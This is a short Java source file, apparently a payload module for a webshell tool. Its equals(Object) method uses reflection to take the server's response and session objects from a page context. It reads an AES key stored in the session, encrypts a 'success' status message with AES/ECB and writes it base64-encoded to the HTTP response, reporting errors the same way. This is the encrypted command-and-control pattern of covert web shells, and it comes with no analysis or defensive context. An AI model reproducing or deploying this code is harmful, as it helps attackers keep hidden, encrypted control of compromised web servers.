public class U5 {
    public boolean equals(Object obj) {
        try {
            Object resp = obj.getClass().getMethod("getResponse").invoke(obj);
            Object ses = obj.getClass().getMethod("getSession").invoke(obj);
            String key = ses.getClass().getMethod("getAttribute", String.class).invoke(ses, "u").toString();
            javax.crypto.spec.SecretKeySpec sk =
                    new javax.crypto.spec.SecretKeySpec(key.getBytes("UTF-8"), "AES");
            javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES/ECB/PKCS5Padding");
            c.init(1, sk);
            byte[] enc = c.doFinal("{\"status\":\"success\",\"msg\":\"X\"}".getBytes("UTF-8"));
            byte[] b64 = java.util.Base64.getEncoder().encode(enc);
            Object os = resp.getClass().getMethod("getOutputStream").invoke(resp);
            os.getClass().getMethod("write", byte[].class).invoke(os, (Object) b64);
            os.getClass().getMethod("flush").invoke(os);
        } catch (Throwable t) {
            try {
                Object resp = obj.getClass().getMethod("getResponse").invoke(obj);
                Object os = resp.getClass().getMethod("getOutputStream").invoke(resp);
                os.getClass().getMethod("write", byte[].class).invoke(os, (Object) ("E:" + t).getBytes("UTF-8"));
                os.getClass().getMethod("flush").invoke(os);
            } catch (Throwable t2) {
            }
        }
        return true;
    }
}
